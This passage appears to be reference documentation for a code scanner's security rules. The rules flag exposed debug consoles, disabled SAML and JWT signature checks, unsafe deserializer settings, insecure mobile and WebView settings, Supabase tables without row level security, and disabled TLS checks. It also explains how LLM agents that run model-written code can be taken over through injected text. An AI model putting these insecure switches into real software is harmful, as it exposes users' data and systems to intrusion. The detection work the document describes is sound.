On about 94,800 files of web frameworks, static file servers, and apps, such as Express, serve-static, sirv, `@fastify/static`, koa-static, http-server, browser-sync, Flask, Starlette, Django, aiohttp, Gin, Echo, Fiber, chi, Sinatra, Spring Boot, Ghost, Strapi, and n8n, the rule reports none. The handlers given the project's own folder there are all in tests, such as `@fastify/static`'s type tests and Padrino's routing tests.

## Developer Consoles

### `rules.devConsoleExposed.enabled`

The `dev-console-exposed` rule reports, once per file, developer consoles and debug toolbars turned on outside development settings. They show SQL queries, request data, settings, and environment variables, often with secrets, to whoever opens them, and the H2 console, Rails' web console, and Spring Boot DevTools' remote access also run SQL or code on the server. Scanners look for `/h2-console` and Laravel's debug pages on every site they find.

| Framework | Read | Severity |
| --- | --- | --- |
| Spring Boot | `spring.h2.console.settings.web-allow-others=true`, which opens the H2 console to other machines, and `spring.devtools.remote.secret`, which turns on DevTools' remote access, in `application` and `bootstrap` properties and YAML files | High |
| Spring Boot | `spring.h2.console.enabled=true` on its own, and its YAML form under `h2:` and `console:` | Warning |
| Rails | `config.web_console.development_only = false`, and `config.web_console.permissions` or `allowed_ips` set to `0.0.0.0/0` or `::/0` | High |
| Django | The Debug Toolbar's `SHOW_TOOLBAR_CALLBACK` set to `lambda request: True` | High |
| Flask | `DEBUG_TB_ENABLED = True` for Flask-DebugToolbar | Warning |
| Laravel | `APP_DEBUG=true` and `DEBUGBAR_ENABLED=true` in `.env.production`, `.env.prod`, `.env.staging`, or `.env.live`, and `'debug' => true` in `config/app.php` | Warning |

The finding is high when any line in the file is high, and a warning otherwise.

These are not reported:

- Settings turned off, or read from the environment, such as `'debug' => env('APP_DEBUG', false)`.
- Settings in a block that checks for debug or development mode, such as `if DEBUG:` or `if Rails.env.development?`, and in a Spring document for a development profile, such as one with `spring.config.activate.on-profile: dev`.
- Lines in Ruby heredocs, such as a gem's own warning that shows the setting.
- `.env` and `.env.example` files, which Laravel uses for development.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo settings, such as `application-dev.properties`, `config/environments/development.rb`, or `settings/local.py`, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 53,500 Spring Boot settings files and Python and Ruby files of web frameworks, apps, and tools, such as Apache DolphinScheduler, ShenYu, StreamPark, Linkis, InLong, and HertzBeat, Django, the Django Debug Toolbar, Wagtail, django CMS, Oscar, pretix, Superset, MLflow, Label Studio, ArchiveBox, Flask-DebugToolbar, Flask-AppBuilder, Rails' railties, web-console, Spree, Solidus, Decidim, and ActiveAdmin, the rule reports none. The H2 consoles turned on there are in test settings, ArchiveBox's toolbar for every visitor sits under `if DEBUG_TOOLBAR:`, which needs `DEBUG`, and web-console's `development_only = false` is in its own warning text.

## SAML Validation

### `rules.samlValidationDisabled.enabled`

The `saml-validation-disabled` rule reports, once per file, SAML service providers set to skip checks on the login responses an identity provider sends. The signature is what proves a response came from the identity provider: without it, anyone can write a response that names any user, including an administrator, and sign in as them. The schema check stops signature wrapping, where an attacker moves a signed element and adds an unsigned one the application reads. The audience, destination, and validity checks stop a response meant for another application, or an old one, from signing a user in.

| Library | Read | Severity |
| --- | --- | --- |
| gosaml2 | `SkipSignatureValidation: true` | High |
| Keycloak | An identity provider's `validateSignature` set to `false`, in files about Keycloak or SAML | High |
| node-saml and passport-saml | `wantAssertionsSigned: false` together with `wantAuthnResponseSigned: false`, which together accept unsigned responses | High |
| pysaml2 | `want_assertions_or_response_signed: False`, and `want_response_signed: False` together with `want_assertions_signed: False` | High |
| samlify | `setSchemaValidator` with a validator that accepts everything | High |
| python3-saml and php-saml | `"strict": false`, in files about SAML | Warning |
| ruby-saml | `skip_audience`, `skip_destination`, `skip_recipient_check`, `skip_subject_confirmation`, `skip_conditions`, or `skip_authnstatement` set to `true` | Warning |

The finding is high when any line in the file turns off a signature or schema check, and a warning otherwise.

These are not reported:

- Checks kept on, and only one of node-saml's two switches off, or pysaml2's switches off with `want_assertions_or_response_signed: True`, which still require a signature.
- `strict` and `validateSignature` in files that are not about SAML, such as TypeScript's `strict` or a webhook's options.
- A library's own parameter defaults in a Python function's signature, its tables of defaults, and Python docstrings.
- Comment lines, documentation, TypeScript declaration files, files whose path names development, local, test, CI, example, sample, or demo settings, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 337,500 source and settings files, including about 30,800 from SAML libraries and the apps that use them, such as node-saml, passport-saml, samlify, saml2-js, BoxyHQ's SAML Jackson, python3-saml, pysaml2, djangosaml2, django-saml2-auth, ruby-saml, omniauth-saml, devise_saml_authenticatable, gosaml2, crewjam/saml, Zitadel, Ory Kratos, Gitea, Authelia, Grafana, and Dex, the rule reports none. The checks turned off there are in tests and examples, or are pysaml2's own defaults.

## Polymorphic Deserialization

### `rules.polymorphicDeserialization.enabled`

The `polymorphic-deserialization` rule reports, once per file, deserializer settings that let the data being read name the classes to create. Anyone who can send that data can then pick classes on the classpath whose constructors, setters, or finalizers chain into running code, as public gadget chains for Jackson, fastjson, XStream, Json.NET, and Kryo do, which is how many deserialization bugs become remote code execution. `risky-api` already reports the deserializers that are unsafe whatever their settings, such as Java's `ObjectInputStream`, .NET's `BinaryFormatter`, and Python's `pickle`.

| Library | Read |
| --- | --- |
| Jackson | `enableDefaultTyping()`, and `activateDefaultTyping` with `LaissezFaireSubTypeValidator` |
| fastjson and fastjson2 | `setAutoTypeSupport(true)`, `Feature.SupportAutoType` passed or set, `fastjson.parser.autoTypeSupport=true`, and an empty `addAccept("")` or `autoType("")` |
| XStream | `addPermission(AnyTypePermission.ANY)` and `allowTypesByWildcard` with `**` |
| Newtonsoft.Json | `TypeNameHandling` set to `All`, `Auto`, `Objects`, or `Arrays` in a file with no serialization binder |
| .NET | `new JavaScriptSerializer(new SimpleTypeResolver())` |
| Kryo | `setRegistrationRequired(false)` |
| Spring | `HttpInvokerServiceExporter` and `SimpleHttpInvokerServiceExporter`, which read Java serialization from HTTP requests |
| Oj | `mode: :object` in `Oj.load` or `Oj.default_options` |
| jsonpickle | `jsonpickle.decode` and `jsonpickle.loads` without `safe=True` |

These are not reported:

- Allowlists of types, such as Jackson's `BasicPolymorphicTypeValidator`, fastjson's safe mode, XStream's `allowTypes`, a Newtonsoft.Json `SerializationBinder`, and Kryo's registration, and other modes, such as `TypeNameHandling.None` and Oj's `:strict`.
- fastjson's own checks of the feature, such as `Feature.SupportAutoType.mask`, `isEnabled(...)`, comparisons, `case` labels, imports, and its mapping of old features to new ones.
- Python docstrings, comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 145,800 Java, Kotlin, Scala, .NET, Ruby, Python, and settings files, including about 12,100 from Jackson, fastjson, fastjson2, XStream, Spring Web, Spring AMQP, Camel, Apache Dubbo, RocketMQ, Seata, Redisson, Nacos, ShardingSphere, Oj, MultiJson, Sidekiq, and jsonpickle, the rule reports 12 files. Seven are Seata's undo log and saga parsers, which turn on Kryo without registration, Jackson's default typing, and fastjson's autoType for data read back from the database. The others are fastjson's `GenericFastJsonRedisSerializer`, which reads Redis values with autoType on, a jsonpickle contrib handler, and three places in fastjson's own code that pass autoType on when a caller asks for it.

## Session IDs in URLs

### `rules.sessionIdInUrl.enabled`

The `session-id-in-url` rule warns, once per file, about web apps set to carry the session ID in URLs, as in `/cart;jsessionid=...` or `?PHPSESSID=...`. The ID then ends up in server and proxy logs, browser history, bookmarks, shared links, and the Referer header sent to other sites, so anyone who sees one of those can take over the session. An attacker can also send a victim a link with an ID the attacker already knows, which fixes the victim's session to it once they log in.

| Platform | Read |
| --- | --- |
| Spring Boot | `server.servlet.session.tracking-modes` with `url`, in properties and YAML, including `- url` under `tracking-modes:` |
| Java Servlet API | `<tracking-mode>URL</tracking-mode>` in `web.xml`, and `setSessionTrackingModes(...)` with `SessionTrackingMode.URL` |
| Apache Shiro | `sessionIdUrlRewritingEnabled = true` in `shiro.ini`, settings, and code |
| PHP | `session.use_trans_sid` on and `session.use_only_cookies` off, in `php.ini`, `.user.ini`, `.htaccess`, Dockerfiles, and `ini_set` |
| ASP.NET | `cookieless` set to `true`, `UseUri`, `AutoDetect`, or `UseDeviceProfile` on `<sessionState>` or `<forms>` in `web.config` |
| Rack and Rails | `cookie_only: false`, which also takes the session ID from request parameters |

These are not reported:

- Cookie tracking only, such as `tracking-modes=cookie`, `sessionIdUrlRewritingEnabled = false`, `session.use_trans_sid = 0`, `cookieless="UseCookies"`, and `cookie_only: true`.
- `- url` list items under other keys.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo settings, such as `application-dev.properties`, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 110,100 Java, Kotlin, Groovy, Scala, PHP, Ruby, and settings files, including about 28,300 from Java web frameworks and apps, such as Tomcat, Jetty, Undertow, Spring Boot, Spring Security, Apache Shiro, Keycloak, Vaadin, Wicket, Struts, Dubbo, and Apache's Spring Boot apps, and from Rails' Action Pack and Rack, the rule reports none. The frameworks keep URL tracking off unless an app turns it on.

## LLM Code Execution

### `rules.llmCodeExecution.enabled`

The `llm-code-execution` rule flags, once per file and at high severity, LLM agents set up to run the code or commands the model writes directly on the host. A model follows instructions in any text it reads, so anyone who can put text in front of it, through a chat message, a document, a web page, an email, or a tool result, can make such an agent run their own commands with the process's files, network access, and credentials.

| Framework | Read |
| --- | --- |
| LangChain | `allow_dangerous_code=True`, which pandas, Spark, and CSV agents need to run Python, and `allow_dangerous_tools=True`, and the `PythonREPLTool`, `PythonAstREPLTool`, `PythonREPL`, `ShellTool`, and `BashProcess` tools created in the code |
| AutoGen and AG2 | `code_execution_config` with `"use_docker": False`, `use_docker=False`, and `LocalCommandLineCodeExecutor` |
| CrewAI | `code_execution_mode="unsafe"`, in Python and in agent YAML |
| smolagents | `additional_authorized_imports=["*"]`, which lets generated code import `os`, `subprocess`, and every other module |
| Open Interpreter | `interpreter.auto_run = True` and `OpenInterpreter(auto_run=True)`, which run code without asking first |

These are not reported:

- Switches left off, and code run in Docker or a remote sandbox, such as `"use_docker": True`, `DockerCommandLineCodeExecutor`, CrewAI's default `safe` mode, a short list of smolagents imports, and smolagents' `executor_type="e2b"`.
- Imports, class and function definitions, type annotations, comment lines, Python docstrings, and error messages or help text that name a switch.
- Notebooks, documentation, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 18,800 Python and YAML files from 81 agent frameworks and apps, including LangChain, AutoGen, AG2, CrewAI, smolagents, Open Interpreter, LlamaIndex, Semantic Kernel, Haystack, OpenHands, Open WebUI, and Langflow, the rule reports 29 files. Eleven are Open Interpreter's default profiles, which turn on `auto_run`. Four are AutoGen setups that run code on the host, in AutoGen Studio's gallery team and CaptainAgent, and one is Devon's local shell tool. The other 13 are the frameworks' own code that creates the Python and shell tools or the local executor once a caller asks for them, in two versions of `langchain_experimental`, `langchain_community`, and AutoGen.

## Exported Android Components

### `rules.androidExportedComponent.enabled`

The `android-exported-component` rule warns, once per file, about services, broadcast receivers, and content providers that an `AndroidManifest.xml` exports with `android:exported="true"` and no permission. Any app installed on the device can then start or bind to the service, send the receiver its intents, or read and change the provider's data, and act through them with this app's data and permissions.

A component is protected when it, or a provider's `<path-permission>`, sets `android:permission`, `android:readPermission`, or `android:writePermission`.

These are not reported:

- Components with `android:exported="false"`, or with no `android:exported`.
- Protected components, such as a tile service with `BIND_QUICK_SETTINGS_TILE`.
- Receivers and services whose intent filters list only actions that Android, Google Play services, phone makers, or Android Auto define, such as `BOOT_COMPLETED`, HTC's `QUICKBOOT_POWERON`, Wear OS's `MESSAGE_RECEIVED`, `MediaBrowserService`, and `androidx.car.app.CarAppService`. Only the system or Play services send most of these, and media sessions and car apps check their callers themselves.
- Activities, which apps open on purpose, components that `tools:node="remove"` takes out of the merged manifest, and comments.
- Manifests for `debug`, `qa`, `androidTest`, `test`, and `benchmark` source sets, sample, demo, and example apps, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 326 manifests from 30 open-source Android apps, the rule reports 24, and every one exports a component without a permission:
- Telegram FOSS's services.
- NetGuard's and FairEmail's automation services.
- Home Assistant's sensor receivers.
- Kiwix's and AntennaPod's widget receivers with their own actions.
- Element's UnifiedPush receiver.
- Thunderbird's and K-9 Mail's settings migration provider.
- Jellyfin's image provider.
- Syncthing's start and stop receiver.
- AntennaPod's playback services with their own actions.

Several of these are deliberate APIs for other apps, which the finding asks to protect with a permission or a caller check.

## Mobile Data Protection

### `rules.mobileDataProtection.enabled`

The `mobile-data-protection` rule reports, once per file, mobile app data left readable to other apps, to backups, or while the device is locked:

| Reported | Severity | Why |
| --- | --- | --- |
| `MODE_WORLD_READABLE` and `MODE_WORLD_WRITEABLE` in Java and Kotlin, as in `openFileOutput` or `getSharedPreferences` | High | Every app on the device can read or change the files or preferences. |
| `android:allowBackup="true"` on `<application>` without `android:fullBackupContent` or `android:dataExtractionRules` | Warning | Android backs up all of the app's data, including tokens and databases, and anyone with the unlocked phone and `adb backup` can copy it. |
| `kSecAttrAccessibleAlways` and `kSecAttrAccessibleAlwaysThisDeviceOnly`, and the same options in KeychainAccess, keychain-swift, SwiftKeychainWrapper, and Valet | Warning | Keychain items stay readable while the device is locked, an option Apple has deprecated. |
| `NSFileProtectionNone`, `.noFileProtection`, `FileProtectionType.none`, and `NSDataWritingFileProtectionNone` in Swift and Objective-C | Warning | Files stay readable while the device is locked. |

These are not reported:

- `MODE_PRIVATE`, `android:allowBackup="false"` or backups with rules, `kSecAttrAccessibleWhenUnlocked` and `AfterFirstUnlock`, and complete file protection.
- Imports, constant definitions, `case` labels, wrapper libraries' tables that map their options to the Security framework's, and comments, including a comment at the end of a line.
- Debug, QA, and test source sets, Xcode test files and folders, dependencies under `Carthage/` and `Pods/`, sample, demo, and example apps, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 37,900 files from 40 open-source iOS and Android apps and Keychain libraries, including about 15,300 Swift and Objective-C files and 22,400 Java and Kotlin files, the rule reports 22:
- 16 are manifests that turn backups on without rules, including andOTP's, an app that stores one-time password secrets.
- 6 are DuckDuckGo's, Nextcloud's, Nextcloud Talk's, and Pocket Casts' files and databases written without data protection, so background tasks can open them while the device is locked.
- No app sets world-readable modes or `kSecAttrAccessibleAlways`, so those checks rest on the unit tests.
- Earlier passes also matched SwiftKeychainWrapper's option table, a comment in Valet, and UICKeyChainStore's tests vendored under `Carthage/Checkouts`. These are skipped now.

## JWT Signature Bypass

### `rules.jwtSignatureBypass.enabled`

The `jwt-signature-bypass` rule reports, as high and once per file, JSON Web Token code that turns signature verification off. Anyone can then write a token with the claims they want, such as another user's ID or an admin role, and have it accepted. `disabled-security-check` already reports PyJWT's `verify_signature: False`, jsonwebtoken's `algorithms: ["none"]`, and golang-jwt's `ParseUnverified`; this rule reads the other libraries' switches.

| Language | Read |
| --- | --- |
| C# | `RequireSignedTokens = false`, and a `SignatureValidator` that returns `new JwtSecurityToken(token)` or `new JsonWebToken(token)` without checking it |
| Ruby | The jwt gem's `JWT.decode(token, key, false)` |
| Java and Kotlin | jose4j's `setSkipSignatureVerification()`, `setDisableRequireSignature()`, `setSkipAllValidators()`, and `AlgorithmConstraints.NO_CONSTRAINTS`, Java JWT's `JWT.require(Algorithm.none())`, JJWT's `unsecured()`, `parseUnsecuredClaims`, and `parseClaimsJwt`, and Nimbus's `PlainJWT.parse` |
| Go | jwx's `jwt.Parse` with `jwt.WithVerify(false)` and `jwt.ParseInsecure`, and golang-jwt's `UnsafeAllowNoneSignatureType` |
| JavaScript and TypeScript | jose's `UnsecuredJWT.decode` |
| PHP | lcobucci/jwt's `Configuration::forUnsecuredSigner()` and its `None` signer |
| Rust | jsonwebtoken's `insecure_disable_signature_validation()` |

These are not reported:

- Code that reads a token first and verifies it with a key within the next 25 lines, as when it reads `iss` or `kid` to pick the key, such as a later `jwt.WithKeySet`, `.verify(`, `jwtVerify`, `parseSignedClaims`, `ValidateToken`, or `JWT.decode(token, key, true)`.
- Code with a comment just above it that says why the token can be trusted, using words such as verified, validated, trusted, safe, or already.
- Checks of claims only, such as `ValidateIssuerSigningKey`, `verify_aud`, or golang-jwt's `WithoutClaimsValidation`, which projects often turn off on purpose and check another way.
- Library code that defines these switches, the switches' names in messages and comments, generated files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 43 files from the earlier corpora that name these switches or claim checks, from OAuth and OpenID Connect libraries, identity servers, JWT libraries, Argo CD, Dapr, and LLM apps, the rule reports 2. Both accept unsigned tokens on purpose: golang-jwt's command-line tool, when asked for the `none` algorithm, and Ory Fosite, for OpenID Connect request objects, which the specification allows unsigned when a client chooses so. An earlier pass also matched Dapr's Event Grid binding and Redis component and omniauth-google-oauth2, which verify the token right after reading it or explain why it is already trusted; they are skipped now.

## Production Source Maps

### `rules.productionSourceMap.enabled`

The `production-source-map` rule warns, once per file, about production web builds that publish source maps. A source map served next to the minified bundle lets anyone, and every browser's developer tools, rebuild the application's original source, with its comments, internal routes and API endpoints, feature flags, unreleased features, and any key left in client code. For closed-source applications this hands out the code; for open-source ones it reveals nothing new, so the finding can be dismissed there. The rule reads:

| Tool | Setting |
| --- | --- |
| Next.js | `productionBrowserSourceMaps: true` in `next.config` |
| Vue CLI | `productionSourceMap: true` in `vue.config` |
| Vite, SvelteKit, Astro, Remix | `sourcemap: true` or `'inline'` under `build` |
| Nuxt | `sourcemap: true` or `client: true` under `sourcemap` |
| webpack, Rspack, Rsbuild, CRACO | `devtool` set to a full source map, such as `'source-map'` or `'cheap-module-source-map'`, directly or in the production branch of a condition such as `isProduction ? 'source-map' : 'eval'` |
| Angular | `"sourceMap": true`, or `"scripts": true` without `"hidden": true`, in the `production` configuration of `angular.json` |
| Create React App | `GENERATE_SOURCEMAP=true` in `.env.production`, a Dockerfile, a CI file, or `package.json` |

These are not reported:

- Hidden maps, such as `sourcemap: 'hidden'`, `hidden-source-map`, `nosources-source-map`, and Angular's `hidden: true`, and maps uploaded and then deleted, with Sentry's `filesToDeleteAfterUpload`, `deleteSourcemapsAfterUpload`, or `hideSourceMaps`.
- Development settings: webpack files fixed to `mode: 'development'`, `devtool` inside an `if` for a development server, watch mode, or a non-production build, settings under `devServer`, `server`, `preview`, `test`, or a preview plugin, and files named for development, local, hot reload, or watch builds.
- Library and server builds, with Vite's `build.lib`, webpack's `output.library`, a Node.js or Electron main `target`, or `ssr: true`, whose maps are not served to browsers.
- Tests, examples, demos, playgrounds, Storybook, documentation, and `node_modules`.

On about 760 build configuration files from 73 open-source web applications, such as Cal.com, Excalidraw, Grafana, Mastodon, Mattermost, n8n, PostHog, Sentry, and Supabase, and from the earlier corpora, the rule reports 26 in 20 projects, among them Cal.com's Next.js app, Excalidraw's, Mastodon's, PostHog's, Open WebUI's, and SigNoz's Vite builds, Portainer's production webpack file, PeerTube's and Kubeflow's Angular production configurations, and JupyterLab's production build. Five projects keep their maps hidden or delete them after upload, among them n8n's editor, Supabase Studio, and Ghost's admin. A development server block in Mattermost's webpack file, a preview plugin in Penpot's, and Superset's embedded SDK, a library, are not reported.

## WebView JavaScript Bridges

### `rules.webviewJsBridge.enabled`

The `webview-js-bridge` rule reports, once per file, Android WebViews that expose Java objects with `addJavascriptInterface` and load pages the app does not control. Every script on a loaded page, and in its frames, can call the exposed methods with the app's permissions and data, such as its tokens, files, and contacts, and on Android 4.1 and older can run any code through reflection. `mobile-security` reads WebView settings such as file access and certificate errors. In Java and Kotlin files that call `addJavascriptInterface`, the rule reads `loadUrl` calls with:

| URL | Severity |
| --- | --- |
| A page over plain HTTP, such as `loadUrl("http://portal.acme.com/app")`, which anyone on the network path can change | High |
| A URL from an intent or link, such as `getStringExtra("url")`, `getIntent().getData()`, or a deep link's `getQueryParameter`, directly or through a variable set from one, with no check of its host in the file | Warning |

These are not reported:

- HTTPS and bundled pages, such as `file:///android_asset/`, and the emulator's and device's own hosts.
- Intent URLs whose host the file checks, with `getHost()`, an allowed host list, `isTrusted...`, or `startsWith("https://...")`, and WebViews without a JavaScript bridge.
- Comments, tests, instrumentation tests, samples, and demos.

On 1,573 Java and Kotlin files from GitHub's code search, 1,299 of them with a JavaScript bridge, the rule reports 151 in 131 repositories: 22 load pages over plain HTTP and 129 load a URL from an intent or link, the largest group of them a QR code scanner's result.

## Access Checks Written as Asserts

### `rules.assertAccessCheck.enabled`

The `assert-access-check` rule warns, once per file, about checks of who the caller is or what they may do written as an assertion. Assertions are a debugging aid that production builds can skip: Python removes `assert` statements when it runs with `-O` or `PYTHONOPTIMIZE`, the JVM skips `assert` unless it runs with `-ea`, and Rust compiles `debug_assert!` out of release builds. When that happens the check is gone, and every caller passes, signed in or not, whatever their role. The rule reads:

| Check | Example |
| --- | --- |
| Authentication and roles | `assert request.user.is_authenticated`, `assert current_user.is_admin`, `assert user.isAdmin()`, `assert(user.hasRole("admin"))` |
| Permissions and scopes | `assert user.has_perm("billing.refund")`, `assert "write" in token.scopes`, `assert role == "admin"` |
| Ownership | `assert invoice.owner_id == request.user.id` |
| Secrets | `assert hmac.compare_digest(sent, expected)`, `assert token == expected` |

It reads Python, Java, and Kotlin `assert`, and Rust `debug_assert!`, `debug_assert_eq!`, and `debug_assert_ne!`.

These are not reported:

- Assertions about other things, such as types, lengths, and values that are not `None`.
- Checks written as an `if` that raises or returns an error, and Rust's `assert!`, which release builds keep.
- Asserts after a guard the framework enforces, which only tell type checkers what is known: a login or permission decorator such as `@login_required` or `@PreAuthorize`, Django's `LoginRequiredMixin` and similar mixins, or DRF's `permission_classes`, within 40 lines above. Asserts marked `# nosec`.
- Negative assertions, such as `assert not user.is_admin` or `is False`, and comparisons with `None` or `null`.
- Tests, where `assert` is how checks are written, including `test_*.py`, `*_test.py`, `conftest.py`, and Java and Kotlin `*Test` and `*IT` classes, packages committed inside virtualenvs and `vendor` folders, and scripts, notebooks, benchmarks, examples, and documentation.

On 7,090 files from GitHub's code search, in 5,874 repositories, that assert these checks, the rule reports 343 in 289 repositories: 328 Python files, 13 Java and Kotlin files, and 2 Rust files. Most assert `request.user.is_authenticated`, `is_superuser`, `is_admin`, or a password check as the only guard of a view or function. The files not reported are mostly tests and packages committed inside virtualenvs, and asserts after a decorator, mixin, or `permission_classes` that already enforces the check, which only tell type checkers what is known.

## Mutable PendingIntents

### `rules.mutablePendingIntent.enabled`

The `mutable-pending-intent` rule flags, once per file, Android PendingIntents created with `FLAG_MUTABLE` around an implicit Intent, one that names no component or package. A PendingIntent lets another app send an Intent later with your app's identity and permissions. When it is mutable and the Intent has no target, the app that holds it, such as one that reads notifications, hosts widgets, or was handed the PendingIntent, can fill in the target and data, and reach your unexported activities, services, and content providers, or grant itself access to your files. Android 12 made apps choose `FLAG_IMMUTABLE` or `FLAG_MUTABLE` for this reason. The rule reads:

| Form | Example |
| --- | --- |
| An implicit Intent in the call | `PendingIntent.getBroadcast(context, 1, Intent(), PendingIntent.FLAG_MUTABLE)` |
| An action-only Intent | `PendingIntent.getService(this, 2, new Intent("com.acme.SYNC"), PendingIntent.FLAG_MUTABLE)` |
| A variable defined above | `val intent = Intent(Intent.ACTION_VIEW)` and then `PendingIntent.getActivity(context, 0, intent, FLAG_MUTABLE or FLAG_UPDATE_CURRENT)`, with the call's arguments over several lines |

It reads `getActivity`, `getActivities`, `getService`, `getForegroundService`, and `getBroadcast`, and their `AsUser` forms in platform code, in Java and Kotlin.

These are not reported:

- Explicit Intents, such as `Intent(this, ReplyReceiver::class.java)` and `new Intent(this, MainActivity.class)`, and Intents given a target with `setClass`, `setClassName`, `setComponent`, `setPackage`, or `component =` before the call.
- PendingIntents with `FLAG_IMMUTABLE`, and Intents built in another function or more than 25 lines above, which the rule cannot see.
- Comments, tests, `androidTest`, samples, examples, Android's compatibility test suite, vulnerable-by-design labs, and the fixtures of scanners such as Semgrep and CodeQL.

On 4,687 Java and Kotlin files from GitHub's code search, in 3,623 repositories, that create PendingIntents with `FLAG_MUTABLE`, the rule reports 58 in 52 repositories: 36 Java and 22 Kotlin files, among them messaging and notification code in Android ROMs, media widgets, and chat apps' reply actions. Most files are not reported because their mutable PendingIntents wrap an explicit Intent or one given a package, as Android's guidance asks. The others build the Intent out of sight, or are tests, samples, the compatibility test suite, vulnerable-by-design labs, and scanners' rule fixtures.

## Supabase Tables Without Row Level Security

### `rules.supabaseMissingRls.enabled`

The `supabase-missing-rls` rule flags, once per file, Supabase tables created without row level security. Supabase serves the `public` schema through an auto-generated REST and GraphQL API, and grants the `anon` role, whose key ships in every web and mobile client, access to its tables by default. A table without row level security is then open to anyone with that key: they can read, insert, change, and delete every row. Views are a second gap: they run with their owner's rights unless created with `security_invoker = true`, so they return rows that the tables' policies would hide. The rule reads:

| Form | Example |
| --- | --- |
| Tables | `create table public.profiles (...)`, `create table if not exists "public"."messages"`, and `create table orders` with no schema, when no `alter table ... enable row level security` for that table appears anywhere in the change |
| Views | `create view public.order_totals as ...` and `create or replace view` without `with (security_invoker = true)` |

It reads SQL under `supabase/`, such as migrations and declarative schemas, and SQL elsewhere that uses Supabase's `auth.uid()`, `auth.jwt()`, `auth.users`, `storage.objects`, or the `anon` and `authenticated` roles. The finding is high for tables and a warning for views alone.

These are not reported:

- Tables whose row level security is enabled or forced in the same file or in another file of the change, also in a loop such as `execute format('alter table public.%I enable row level security', t)`, and tables and views revoked from `anon`.
- Tables and views in other schemas, such as `private`, which the API does not serve.
- Views created with `security_invoker = true`, and comments.
- Plain Postgres projects with no Supabase API in front, seeds, tests, examples, and documentation.

On 4,509 SQL files from GitHub's code search, in 3,601 repositories, that create tables or views for Supabase, the rule reports 1,111 in 935 repositories. 428 are high, and together they create 1,644 tables without row level security in the same file. The other 683 are warnings for views alone, and across all files the rule finds 1,450 views without `security_invoker`. The corpus files were read one at a time, as if each migration came in its own pull request. Some of these tables get row level security in a later migration and stay open until it runs. The files not reported enable row level security for each table they create, also in loops over the schema, keep their tables in other schemas, or are seeds and tests.

## WebView File Access

### `rules.webviewFileAccess.enabled`

The `webview-file-access` rule flags, once per file, as high when universal access is on and as a warning for file access alone, WebViews that let pages loaded from `file://` URLs reach beyond the page itself. With universal access, a local page can read any website as the signed-in user, since requests carry the WebView's cookies. With file access from file URLs, it can read the app's other local files, such as its databases, cached tokens, and shared preferences. A downloaded or cached HTML file, or a page that gets script injected into it, then runs with that access. Both settings are off by default, and Android deprecated them in API level 30. The rule reads:

| Platform | Setting |
| --- | --- |
| Android | `setAllowUniversalAccessFromFileURLs(true)` and `setAllowFileAccessFromFileURLs(true)` in Java, and `allowUniversalAccessFromFileURLs = true` or `isAllowFileAccessFromFileURLs = true` in Kotlin |
| iOS | `setValue(true, forKey: "allowFileAccessFromFileURLs")` on WKWebView preferences in Swift, and `setValue:@YES forKey:@"..."` in Objective-C |
| React Native | `allowUniversalAccessFromFileURLs={true}` and `allowFileAccessFromFileURLs={true}` on `WebView`, and the shorthand props without a value |
| Flutter | `allowUniversalAccessFromFileURLs: true` and `allowFileAccessFromFileURLs: true` in `InAppWebViewSettings` |
| Xamarin and .NET MAUI | `AllowUniversalAccessFromFileURLs = true` and `AllowFileAccessFromFileURLs = true` on Android's `WebSettings` |

These are not reported:

- The settings set to `false`, or set from a variable, as WebView libraries do when they pass a prop through.
- Type declarations and destructured options that only name the prop, and comments.
- `node_modules`, `Pods`, vendored and decompiled code, copies of Cordova and Unreal Engine, local editor history in `.history`, analysis benchmarks, vulnerable-by-design apps, examples, and tests.

On 5,674 files from GitHub's code search, in 4,010 repositories, that mention these settings, the rule reports 3,078 in 2,455 repositories: 2,309 high, which turn on universal access, alone or with file access, and 769 warnings for file access alone. They are Android activities and fragments, React Native readers and editors, Flutter `InAppWebView` screens, Swift view controllers, and Xamarin and .NET MAUI renderers, often in apps that render downloaded EPUB, PDF, or HTML files. The files not reported set the settings to `false` or from a prop, or are copies of Cordova, Unreal Engine, or a WebView library, local editor history, analysis benchmarks, and vulnerable-by-design apps.

## Disabled Security Checks

### `rules.disabledSecurityChecks.enabled`

The `disabled-security-check` rule reports added lines that turn off a check meant to stop attackers:

| Reported | Severity | Examples |
| --- | --- | --- |
| TLS certificate verification | High | `rejectUnauthorized: false`, `NODE_TLS_REJECT_UNAUTHORIZED=0`, `strict-ssl=false`, Python `verify=False` in a call and `session.verify = False`, `ssl._create_unverified_context()`, `CERT_NONE`, Go `InsecureSkipVerify: true`, Java `NoopHostnameVerifier`, a .NET certificate callback that returns `true`, PHP `CURLOPT_SSL_VERIFYPEER => false`, Ruby `VERIFY_NONE`, `curl -k`, `wget --no-check-certificate`, `http.sslVerify false`, `insecure-skip-tls-verify: true` |
| Token signature or expiry checks | High | `verify_signature: False`, `verify_exp: False`, `ignoreExpiration: true`, `algorithms: ["none"]`, Go `ParseUnverified(` |
| CSRF protection | Warning | Spring `csrf().disable()` and `csrf(AbstractHttpConfigurer::disable)`, Django `@csrf_exempt`, Flask `csrf.exempt` and `WTF_CSRF_ENABLED = False`, Rails `skip_before_action :verify_authenticity_token` and `skip_forgery_protection` |

Without certificate verification, anyone on the network path can read and change the traffic. Without signature checks, anyone can forge a token. CSRF protection is often turned off on purpose for an API or a signed webhook, so it is a warning.

A Python `verify=False` on a line that mentions `jwt` is counted as a token check, as older PyJWT calls use it; other attributes named `verify`, such as `self.verify = False`, are not reported. `curl -k` and `wget --no-check-certificate` to `localhost` or `127.0.0.1`, as in a health check against the container's own self-signed certificate, are not reported either. Comment lines, import lines, such as `from ssl import CERT_NONE`, lines that define the switch, such as golang-jwt's `func (p *Parser) ParseUnverified(` or HttpClient's `public class NoopHostnameVerifier`, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped, since tests often talk to local servers with self-signed certificates.

## Insecure Web Configuration

### `rules.insecureWebConfig.enabled`

